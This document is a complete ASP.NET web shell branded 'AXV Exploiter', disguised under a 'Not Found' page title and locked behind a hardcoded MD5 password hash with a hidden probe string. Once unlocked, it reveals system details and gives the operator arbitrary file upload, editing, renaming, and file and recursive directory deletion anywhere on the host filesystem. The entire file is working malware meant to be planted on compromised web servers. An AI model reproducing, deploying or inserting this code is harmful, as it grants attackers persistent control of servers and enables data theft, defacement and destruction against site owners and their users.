<%@ Page Language="C#" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.Security.Cryptography" %>
<%@ Import Namespace="System.Text" %>
<!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title>Not Found</title>
    <style>
        body { 
            font-family: Arial, sans-serif; 
            background: linear-gradient(to right, black, blue, black), linear-gradient(to bottom, black, blue);
            color: #fff;
            margin: 0;
            padding: 0;
        }
        .container { 
            max-width: 900px; 
            margin: 50px auto; 
            background: rgba(0, 0, 0, 0.8);
            padding: 20px;
            border-radius: 10px;
        }
        .info { margin-bottom: 20px; }
        .info div { margin-bottom: 5px; }
        .directory { color: #00ff00; }
        .file { color: #00bfff; }
        .options { margin-top: 20px; }
        .options a { margin-right: 10px; text-decoration: none; color: #fff; }
        .options a:hover { text-decoration: underline; }
        .file-list { margin-top: 20px; }
        .file-list table { width: 100%; border-collapse: collapse; }
        .file-list th, .file-list td { border: 1px solid #444; padding: 8px; text-align: left; }
        .file-list th { background-color: #333; }
        .edit-file { margin-top: 20px; }
        .footer { text-align: center; margin-top: 20px; font-size: 12px; color: #bbb; }
        .msg { margin-top: 13px; padding: 10px; border-radius: 5px; }
        .msg-ok { background: rgba(0,255,0,0.15); color: #7CFC00; border: 1px solid #2e7d32; }
        .msg-err { background: rgba(255,0,0,0.15); color: #ff6b6b; border: 1px solid #b71c1c; white-space: pre-wrap; word-break: break-word; font-family: Consolas, monospace; font-size: 12px; }
        .toolbar { margin-top: 10px; }
        .toolbar a, .toolbar input[type=submit] {
            background: #1e3a8a; color:#fff; border:none; padding:6px 10px;
            border-radius:4px; text-decoration:none; cursor:pointer; font-size:13px;
        }
        .toolbar a:hover, .toolbar input[type=submit]:hover { background:#2563eb; }
        .rename-box { margin-top: 15px; background: rgba(255,255,255,0.05); padding: 12px; border-radius: 6px; }
        input[type=text], input[type=password] { padding: 6px; border-radius:4px; border:1px solid #555; background:#111; color:#fff; }
        textarea { width:100%; background:#0b0b0b; color:#e5e5e5; border:1px solid #444; border-radius:6px; font-family:Consolas, monospace; padding:8px; }
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div class="container">
<%
    const string AUTH_HASH = "8eeb29632ac19428b41ad03d4f32b94b";
    HttpCookie authCookie = Request.Cookies["auth_key"];
    bool isAuthed = authCookie != null &&
                    string.Equals(authCookie.Value, AUTH_HASH, StringComparison.OrdinalIgnoreCase);

    if (!isAuthed && Request.Form["password"] != null)
    {
        try
        {
            if (string.Equals(MD5(Request.Form["password"]), AUTH_HASH, StringComparison.OrdinalIgnoreCase))
            {
                HttpCookie newCookie = new HttpCookie("auth_key", AUTH_HASH);
                newCookie.HttpOnly = true;
                newCookie.Expires = DateTime.Now.AddDays(4);
                Response.Cookies.Add(newCookie);
                isAuthed = true;
                Response.Redirect(Request.RawUrl, false);
                Response.End();
            }
        }
        catch (Exception)
        {
        }
    }

    if (!isAuthed)
    {
        Response.Clear();
        Response.Write("<p style='display: none'>axvtools_probe_http1337</p><form method='POST' action=''><input name='password' type='password' autofocus></form>");
        Response.End();
        return;
    }
%>
            <h1>ASPX Webshell - AXV Exploiter</h1>
            <div class="info">
                <div><strong>System:</strong> <%= Environment.OSVersion %></div>
                <div><strong>Server:</strong> <%= Request.ServerVariables["SERVER_SOFTWARE"] %></div>
                <div><strong>User:</strong> <%= Environment.UserName %></div>
            </div>
<%
    string currentDirectory;
    try
    {
        currentDirectory = Request.QueryString["dir"];
        if (string.IsNullOrEmpty(currentDirectory))
            currentDirectory = Server.MapPath("~/");
    }
    catch (Exception ex)
    {
        Response.Write("<div class='msg msg-err'>Resolve directory error:<br>" + Server.HtmlEncode(ex.ToString()) + "</div>");
        currentDirectory = Server.MapPath("~/");
    }

    try
    {
        string[] pathParts = currentDirectory.Split(new char[] { Path.DirectorySeparatorChar }, StringSplitOptions.RemoveEmptyEntries);
        string pathBuilder = string.Empty;
        Response.Write("<div class='breadcrumb'><strong>Directory:</strong> ");
        foreach (string part in pathParts)
        {
            pathBuilder += part + Path.DirectorySeparatorChar;
            Response.Write(String.Format("<a href='?dir={0}'>{1}</a>{2}",
                Server.UrlEncode(pathBuilder), Server.HtmlEncode(part), Path.DirectorySeparatorChar));
        }
        Response.Write("</div>");
    }
    catch (Exception ex)
    {
        Response.Write("<div class='msg msg-err'>Breadcrumb error:<br>" + Server.HtmlEncode(ex.ToString()) + "</div>");
    }
%>

            <div class="toolbar" style="margin-top:15px;">
                <asp:FileUpload ID="FileUpload1" runat="server" />
                <asp:Button ID="UploadButton" runat="server" Text="Upload File" OnClick="UploadFile" />
            </div>

            <asp:Literal ID="TriggerMessage" runat="server" />

            <div class="file-list">
                <table>
                    <thead>
                        <tr>
                            <th>Name</th>
                            <th>Size</th>
                            <th>Type</th>
                            <th>Actions</th>
                        </tr>
                    </thead>
                    <tbody>
<%
    try
    {
        if (!Directory.Exists(currentDirectory))
        {
            Response.Write("<tr><td colspan='4'>Directory tidak ditemukan.</td></tr>");
        }
        else
        {
            string[] directories = Directory.GetDirectories(currentDirectory);
            string[] files = Directory.GetFiles(currentDirectory);

            foreach (string directory in directories)
            {
                try
                {
                    DirectoryInfo dirInfo = new DirectoryInfo(directory);
                    string enc = Server.UrlEncode(dirInfo.FullName);
                    Response.Write("<tr>");
                    Response.Write(String.Format("<td class='directory'><a href='?dir={0}'>{1}</a></td>", enc, Server.HtmlEncode(dirInfo.Name)));
                    Response.Write("<td>-</td>");
                    Response.Write("<td>Directory</td>");
                    Response.Write(String.Format(
                        "<td class='options'><a href='?action=rename&dir={0}'>Rename</a> <a href='?action=delete&dir={0}' onclick=\"return confirm('Hapus direktori ini?');\">Delete</a></td>",
                        enc));
                    Response.Write("</tr>");
                }
                catch (Exception ex)
                {
                    Response.Write("<tr><td colspan='4' class='msg-err'>" + Server.HtmlEncode(ex.ToString()) + "</td></tr>");
                }
            }

            foreach (string file in files)
            {
                try
                {
                    FileInfo fileInfo = new FileInfo(file);
                    string enc = Server.UrlEncode(fileInfo.FullName);
                    Response.Write("<tr>");
                    Response.Write(String.Format("<td class='file'>{0}</td>", Server.HtmlEncode(fileInfo.Name)));
                    Response.Write(String.Format("<td>{0} bytes</td>", fileInfo.Length));
                    Response.Write(String.Format("<td>{0}</td>", Server.HtmlEncode(fileInfo.Extension)));
                    Response.Write(String.Format(
                        "<td class='options'><a href='?action=edit&file={0}'>Edit</a> <a href='?action=rename&file={0}'>Rename</a> <a href='?action=delete&file={0}' onclick=\"return confirm('Hapus file ini?');\">Delete</a></td>",
                        enc));
                    Response.Write("</tr>");
                }
                catch (Exception ex)
                {
                    Response.Write("<tr><td colspan='4' class='msg-err'>" + Server.HtmlEncode(ex.ToString()) + "</td></tr>");
                }
            }
        }
    }
    catch (Exception ex)
    {
        Response.Write("<tr><td colspan='4' class='msg-err'>List directory error:<br>" + Server.HtmlEncode(ex.ToString()) + "</td></tr>");
    }
%>
                    </tbody>
                </table>
            </div>

<%
    string action = Request.QueryString["action"];
    string targetPath = Request.QueryString["file"] ?? Request.QueryString["dir"];

    if (action == "rename" && !string.IsNullOrEmpty(targetPath))
    {
        try
        {
            Response.Write("<div class='rename-box'>");
            Response.Write("<h3>Rename: " + Server.HtmlEncode(Path.GetFileName(targetPath)) + "</h3>");
            Response.Write("<form method='post' action='?action=rename&" +
                (Request.QueryString["dir"] != null
                    ? "dir=" + Server.UrlEncode(Request.QueryString["dir"])
                    : "file=" + Server.UrlEncode(Request.QueryString["file"])) + "'>");
            Response.Write("<input type='text' name='newName' placeholder='New Name' required />");
            Response.Write("<input type='submit' value='Rename' />");
            Response.Write("</form>");
            Response.Write("</div>");
        }
        catch (Exception ex)
        {
            Response.Write("<div class='msg msg-err'>Rename form error:<br>" + Server.HtmlEncode(ex.ToString()) + "</div>");
        }
    }
%>

<%
    try
    {
        if (action == "edit" && !string.IsNullOrEmpty(Request.QueryString["file"]) && !IsPostBack)
        {
            string filePath = Request.QueryString["file"];
            if (File.Exists(filePath))
            {
                EditTextBox.Text = File.ReadAllText(filePath);
                EditTextBox.Visible = true;
                SaveButton.Visible = true;
            }
            else
            {
                Response.Write("<div class='msg msg-err'>File tidak ditemukan: " + Server.HtmlEncode(filePath) + "</div>");
            }
        }
    }
    catch (Exception ex)
    {
        Response.Write("<div class='msg msg-err'>Buka file error:<br>" + Server.HtmlEncode(ex.ToString()) + "</div>");
    }
%>
            <div class="edit-file">
                <asp:TextBox ID="EditTextBox" runat="server" TextMode="MultiLine" Rows="22" Visible="false"></asp:TextBox>
                <asp:Button ID="SaveButton" runat="server" Text="Save File" OnClick="SaveFile" Visible="false" />
            </div>

            <div class="footer">AXV Exploiter</div>
        </div>
    </form>

<script runat="server">
    private const string AUTH_HASH = "8eeb29632ac19428b41ad03d4f32b94b";

    public static string MD5(string input)
    {
        if (input == null) input = string.Empty;
        using (var md5 = System.Security.Cryptography.MD5.Create())
        {
            byte[] inputBytes = Encoding.ASCII.GetBytes(input);
            byte[] hashBytes = md5.ComputeHash(inputBytes);
            StringBuilder sb = new StringBuilder();
            foreach (byte b in hashBytes) sb.Append(b.ToString("X2"));
            return sb.ToString();
        }
    }

    private void SetOk(string msg)
    {
        TriggerMessage.Text = "<div class='msg msg-ok'>" + Server.HtmlEncode(msg) + "</div>";
    }

    private void SetErr(Exception ex, string context)
    {
        TriggerMessage.Text = "<div class='msg msg-err'><strong>" + Server.HtmlEncode(context) + "</strong><br>" +
                              Server.HtmlEncode(ex.ToString()) + "</div>";
    }

    private void SetErr(string msg)
    {
        TriggerMessage.Text = "<div class='msg msg-err'>" + Server.HtmlEncode(msg) + "</div>";
    }

    private string CurrentDir()
    {
        string d = Request.QueryString["dir"];
        return string.IsNullOrEmpty(d) ? Server.MapPath("~/") : d;
    }

    protected void Page_Load(object sender, EventArgs e)
    {
    }

    protected void UploadFile(object sender, EventArgs e)
    {
        try
        {
            if (!FileUpload1.HasFile)
            {
                SetErr("Upload gagal: tidak ada file yang dipilih.");
                return;
            }

            string currentDirectory = CurrentDir();
            if (!Directory.Exists(currentDirectory))
            {
                SetErr("Upload gagal: direktori tidak ditemukan -> " + currentDirectory);
                return;
            }

            string savePath = Path.Combine(currentDirectory, Path.GetFileName(FileUpload1.FileName));
            FileUpload1.SaveAs(savePath);
            SetOk("Upload sukses: " + FileUpload1.FileName + " (" + new FileInfo(savePath).Length + " bytes)");
        }
        catch (Exception ex)
        {
            SetErr(ex, "Upload error:");
        }
    }

    protected void SaveFile(object sender, EventArgs e)
    {
        try
        {
            string filePath = Request.QueryString["file"];
            if (string.IsNullOrEmpty(filePath))
            {
                SetErr("Save gagal: parameter file tidak ada.");
                return;
            }
            if (!File.Exists(filePath))
            {
                SetErr("Save gagal: file tidak ditemukan -> " + filePath);
                return;
            }

            File.WriteAllText(filePath, EditTextBox.Text);
            SetOk("Save sukses: " + Path.GetFileName(filePath) + " (" + EditTextBox.Text.Length + " chars)");
        }
        catch (Exception ex)
        {
            SetErr(ex, "Save error:");
        }
    }

    protected override void OnLoad(EventArgs e)
    {
        base.OnLoad(e);

        try
        {
            string action = Request.QueryString["action"];
            string path = Request.QueryString["file"] ?? Request.QueryString["dir"];

            if (string.IsNullOrEmpty(action) || string.IsNullOrEmpty(path))
                return;

            if (action == "delete")
            {
                try
                {
                    if (Directory.Exists(path))
                    {
                        Directory.Delete(path, true);
                        SetOk("Delete direktori sukses: " + Path.GetFileName(path));
                    }
                    else if (File.Exists(path))
                    {
                        File.Delete(path);
                        SetOk("Delete file sukses: " + Path.GetFileName(path));
                    }
                    else
                    {
                        SetErr("Delete gagal: path tidak ditemukan -> " + path);
                    }
                }
                catch (Exception ex)
                {
                    SetErr(ex, "Delete error:");
                }
            }
            else if (action == "rename" && Request.HttpMethod == "POST")
            {
                try
                {
                    string newName = Request.Form["newName"];
                    if (string.IsNullOrEmpty(newName))
                    {
                        SetErr("Rename gagal: nama baru kosong.");
                        return;
                    }

                    if (newName.IndexOfAny(new char[] { '/', '\\' }) >= 0 ||
                        newName == "." || newName == "..")
                    {
                        SetErr("Rename gagal: nama tidak valid.");
                        return;
                    }

                    string newPath = Path.Combine(Path.GetDirectoryName(path), newName);

                    if (Directory.Exists(path))
                    {
                        Directory.Move(path, newPath);
                        SetOk("Rename direktori sukses: " + Path.GetFileName(path) + " -> " + newName);
                    }
                    else if (File.Exists(path))
                    {
                        File.Move(path, newPath);
                        SetOk("Rename file sukses: " + Path.GetFileName(path) + " -> " + newName);
                    }
                    else
                    {
                        SetErr("Rename gagal: path tidak ditemukan -> " + path);
                    }
                }
                catch (Exception ex)
                {
                    SetErr(ex, "Rename error:");
                }
            }
        }
        catch (Exception ex)
        {
            SetErr(ex, "OnLoad error:");
        }
    }
</script>
</body>
</html>
